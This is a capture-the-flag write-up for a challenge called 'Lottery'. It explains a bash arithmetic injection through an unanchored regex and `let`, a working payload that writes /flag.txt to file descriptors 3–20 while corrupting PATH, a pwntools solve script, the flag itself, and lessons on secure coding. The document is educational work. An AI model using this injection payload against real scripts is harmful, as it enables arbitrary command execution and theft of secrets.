# Lottery Writeup

**Challenge:** Lottery
**Category:** Misc
**Points:** 500
**Solves:** 0 (first blood!)
**Authors:** SteakEnthusiast, White

## TL;DR

Bash arithmetic injection lets us run arbitrary code. We corrupt PATH to win the lottery, and spray the flag to high-numbered file descriptors to exfiltrate it through the jail's network socket.

**Flag:** `uoftctf{you_won_the_LETtery_(hahahaha_get_it???)}`

---

## The Challenge

We're given a connection to a server running a "lottery" game:

```bash
nc 35.245.30.212 5000
```

After solving a proof-of-work, we get a simple lottery game - guess a random hex number and win. Sounds impossible, right? Let's look at the source code.

## The Vulnerable Script

```bash
#!/bin/bash
echo "Today's lottery!"
echo "Guess the winning ticket (hex):"
read guess

if [[ "$guess" =~ ^[0-9a-fA-F]+ ]]; then
    let "g = 0x$guess" 2>/dev/null
else
    echo "Invalid guess."
    exit 1
fi

ticket=$(head -c 16 /dev/urandom | md5sum | cut -c1-16)
let "t = 0x$ticket" 2>/dev/null

if [[ $g -eq $t ]]; then
    cat /flag.txt
else
    echo "Not a winner. Better luck next time!"
fi
```

## Finding the Bug

At first glance, the script looks safe - it validates that our input is hex with a regex. But wait... look closer at that regex:

```bash
if [[ "$guess" =~ ^[0-9a-fA-F]+ ]]; then
```

See the problem? The `^` anchors to the start, but there's no `$` anchoring to the end! This means our input only needs to *start* with hex characters. Everything after that? Fair game.

So if we input `0hello`, it passes the check because it starts with `0`.

## Bash Arithmetic Injection

Here's where it gets spicy. Our input goes directly into:

```bash
let "g = 0x$guess" 2>/dev/null
```

Bash's `let` command evaluates arithmetic expressions, and it's surprisingly powerful. It supports:
- Variable assignments: `a=5`
- Multiple expressions with comma: `a=1, b=2`
- Array subscripts with command substitution: `a[$(whoami)]`

So if we input `0, PATH=0`, the command becomes:

```bash
let "g = 0x0, PATH=0"
```

This sets `g=0` AND corrupts the PATH environment variable!

## Winning the Lottery (The Easy Part)

When PATH is corrupted, all the external commands fail:
- `head` - command not found
- `md5sum` - command not found
- `cut` - command not found

This means `ticket` becomes empty, and `let "t = 0x$ticket"` evaluates to `t=0`.

Since `g=0` and `t=0`, we win! `$g -eq $t` is true!

But wait... `cat /flag.txt` also fails because PATH is broken. We won the lottery but can't collect our prize. Classic.

## The Exfiltration Problem

We need to read the flag *before* PATH gets corrupted. Bash's array subscript syntax lets us execute commands:

```
0+a[$(cat /flag.txt)], PATH=0
```

The command in `$()` runs first, then PATH gets corrupted. But there's a catch - when code runs inside `$()`, its stdout gets captured (that's how command substitution works). And the `let` command has `2>/dev/null`, so stderr is gone too.

We tried everything:
- `>&2` - nope, goes to /dev/null
- `/dev/tty` - doesn't exist in the jail
- `/proc/self/fd/1` - points to the capture pipe
- Writing to parent process fds - no luck

## The Breakthrough: File Descriptor Spray

Then it hit us - the server is running in [pwn.red/jail](https://github.com/redpwn/jail), a container designed for CTF challenges. The network connection has to be hooked up to *some* file descriptor.

Standard fds 0, 1, 2 are stdin/stdout/stderr. But what about higher numbers? In many jail setups, the network socket gets assigned to fd 3 or higher.

Let's just... try all of them:

```bash
for i in $(seq 3 20); do cat /flag.txt >&$i 2>/dev/null; done
```

This writes the flag to every fd from 3 to 20. If any of them is our network socket, we get the flag!

## The Final Payload

```
0+a[$(for i in $(seq 3 20); do cat /flag.txt >&$i 2>/dev/null; done; echo 0)], PATH=0
```

Breaking it down:
1. `0+a[$(...)], PATH=0` - Valid arithmetic that runs our command then corrupts PATH
2. `for i in $(seq 3 20)` - Loop through file descriptors 3-20
3. `cat /flag.txt >&$i 2>/dev/null` - Try writing flag to each fd
4. `echo 0` - Return 0 so the array subscript is valid
5. `, PATH=0` - Corrupt PATH so `t=0` and we "win"

## The Solve Script

```python
#!/usr/bin/env python3
from pwn import *
import subprocess
import re

HOST = "35.245.30.212"
PORT = 5000

def solve_pow(challenge_line):
    match = re.search(r'sh -s (s\.[A-Za-z0-9+/=]+\.[A-Za-z0-9+/=]+)', challenge_line)
    if not match:
        return None
    challenge = match.group(1)
    result = subprocess.run(
        ['bash', '/tmp/pow', challenge],
        capture_output=True, text=True, timeout=120
    )
    return result.stdout.strip()

def main():
    conn = remote(HOST, PORT)

    # Solve PoW
    pow_prompt = conn.recvuntil(b'solution:').decode()
    for line in pow_prompt.split('\n'):
        if 'sh -s' in line:
            solution = solve_pow(line)
            if solution:
                conn.sendline(solution.encode())
                break

    # Wait for lottery prompt
    conn.recvuntil(b'(hex):')

    # Send payload
    payload = b'0+a[$(for i in $(seq 3 20); do cat /flag.txt >&$i 2>/dev/null; done; echo 0)], PATH=0'
    conn.sendline(payload)

    # Get flag!
    response = conn.recvall(timeout=5).decode()
    print(response)
    conn.close()

if __name__ == "__main__":
    main()
```

## The Flag

```
uoftctf{you_won_the_LETtery_(hahahaha_get_it???)}
```

LET... `let`... I see what you did there.

## Lessons Learned

1. **Regex anchoring matters** - Always use `^pattern$` if you want to match the whole string
2. **Bash arithmetic is dangerous** - Never put user input in `let` or `$(())`
3. **File descriptors are sneaky** - In containerized environments, network sockets might be on unexpected fds
4. **When stuck, spray and pray** - Sometimes brute forcing all possibilities is the answer

## Timeline

This challenge had 0 solves during the CTF, making this a first blood... retroactively? The key insight about high-numbered file descriptors came after a lot of failed attempts at redirecting output through conventional means.

---

*Writeup by someone who spent way too long trying to write to /dev/tty*
